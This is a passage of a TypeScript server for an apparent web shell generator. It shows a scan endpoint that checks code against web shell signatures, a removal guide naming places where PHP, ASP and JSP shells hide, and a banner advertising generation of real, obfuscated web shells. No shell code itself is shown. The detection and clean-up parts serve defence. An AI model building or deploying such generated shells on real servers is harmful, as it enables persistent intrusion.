            description: s.description,
            severity: s.severity,
            platforms: s.platforms
          }))
        }, req);
      }
      
      // ==========================================
      // SCAN CODE FOR WEBSHELL PATTERNS
      // ==========================================
      if (path === '/api/scan' && req.method === 'POST') {
        const body = await req.json();
        const { code } = body;
        
        if (!code) {
          return middleware.createResponse({ error: 'Code required for scanning' }, req, { status: 400 });
        }
        
        const findings = detectionSignatures
          .filter(sig => {
            if (sig.type === 'regex') {
              try {
                return new RegExp(sig.pattern, 'i').test(code);
              } catch { return false; }
            } else {
              return code.toLowerCase().includes(sig.pattern.toLowerCase());
            }
          })
          .map(sig => ({
            pattern: sig.pattern,
            type: sig.type,
            description: sig.description,
            severity: sig.severity
          }));
        
        const riskScore = findings.reduce((score, f) => {
          switch (f.severity) {
            case 'critical': return score + 10;
            case 'high': return score + 7;
            case 'medium': return score + 4;
            case 'low': return score + 1;
            default: return score;
          }
        }, 0);
        
        return middleware.createResponse({
          scanned: true,
          codeLength: code.length,
          findingsCount: findings.length,
          riskScore: Math.min(riskScore, 100),
          riskLevel: riskScore >= 20 ? 'HIGH' : riskScore >= 10 ? 'MEDIUM' : 'LOW',
          findings,
          recommendation: findings.length > 0 
            ? 'This code matches known web shell patterns. Review before deployment.'
            : 'No web shell patterns detected.'
        }, req);
      }
      
      // ==========================================
      // REMOVAL GUIDE
      // ==========================================
      if (path === '/api/removal/guide' && req.method === 'GET') {
        const lang = url.searchParams.get('language');
        const shells = lang ? getShellsByLanguage(lang) : allShells;
        
        const guide = {
          generalSteps: [
            '1. Identify all web shell files using file integrity monitoring',
            '2. Isolate affected server from network immediately',
            '3. Backup logs for forensic analysis before cleanup',
            '4. Delete identified web shell files',
            '5. Check for persistence mechanisms (scheduled tasks, startup items)',
            '6. Review all recently modified/uploaded files',
            '7. Reset all credentials that may have been compromised',
            '8. Patch the vulnerability that allowed initial upload',
            '9. Restore from clean backup if available',
            '10. Implement additional security controls to prevent recurrence'
          ],
          languageSpecific: {} as Record<string, string[]>
        };
        
        // Add language-specific steps
        if (lang === 'php' || !lang) {
          guide.languageSpecific['php'] = [
            'Check upload directories: /uploads/, /images/, /temp/',
            'Look for .user.ini files with auto_prepend_file directives',
            'Examine .htaccess for AddType overrides',
            'Scan for GIF/JPEG files containing PHP code',
            'Check session storage for serialized objects'
          ];
        }
        if (lang === 'asp' || lang === 'aspx' || !lang) {
          guide.languageSpecific['asp/aspx'] = [
            'Check /bin/ directory for compiled DLL backdoors',
            'Review Global.asax for event handler hooks',
            'Check web.config for handler mappings',
            'Look for files with double extensions (.asp;.jpg)'
          ];
        }
        if (lang === 'jsp' || !lang) {
          guide.languageSpecific['jsp'] = [
            'Check WEB-INF/classes for compiled servlets',
            'Review web.xml for servlet definitions',
            'Look for JSP files outside expected directories',
            'Check WAR file contents'
          ];
        }
        
        return middleware.createResponse(guide, req);
      }
      
      // 404 Handler
      return middleware.createResponse({
        error: 'Not Found',
        endpoints: [
          'GET /health',
          'GET /api/shells',
          'GET /api/shells/:shellId',
          'POST /api/generate',
          'GET /api/detection/signatures',
          'POST /api/scan',
          'GET /api/removal/guide'
        ]
      }, req, { status: 404 });
      
    } catch (error: any) {
      logger.error('Request processing failed', error, { path });
      return middleware.createResponse(
        { error: error.message || 'Internal server error' },
        req,
        { status: 500 }
      );
    }
  }
});

// ============================================================================
// STARTUP
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🐚 SECURITI WEB SHELL GENERATOR (REAL)                     ║
║   ─────────────────────────────                               ║
║   Actual Working Web Shell Generation                         ║
║                                                               ║
║   ⚠️  WARNING: Generates REAL web shells!              ⚠️   ║
║   For AUTHORIZED testing only!                                ║
║                                                               ║
║   Features:                                                   ║
║   • ${allShells.length} Real Web Shell Templates                          ║
║   • PHP (${phpShells.length} variants)                                    ║
║   • ASP/ASPX (${aspShells.length} variants)                                 ║
║   • JSP (${jspShells.length} variants)                                     ║
║   • Python (${pythonShells.length} variants)                                 ║
║   • Obfuscation Techniques                                     ║
║   • Steganography Methods                                      ║
║   • Detection Signature Database                               ║
║   • Custom Shell Generator                                     ║
║   • Code Scanner                                               ║
║   • Removal Guide                                              ║
║   • Authentication Required                                    ║
║   • Full Audit Logging                                         ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                          ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

logger.info('Web Shell Generator started', { port: PORT, mode: 'REAL', totalShells: allShells.length });

export { server };
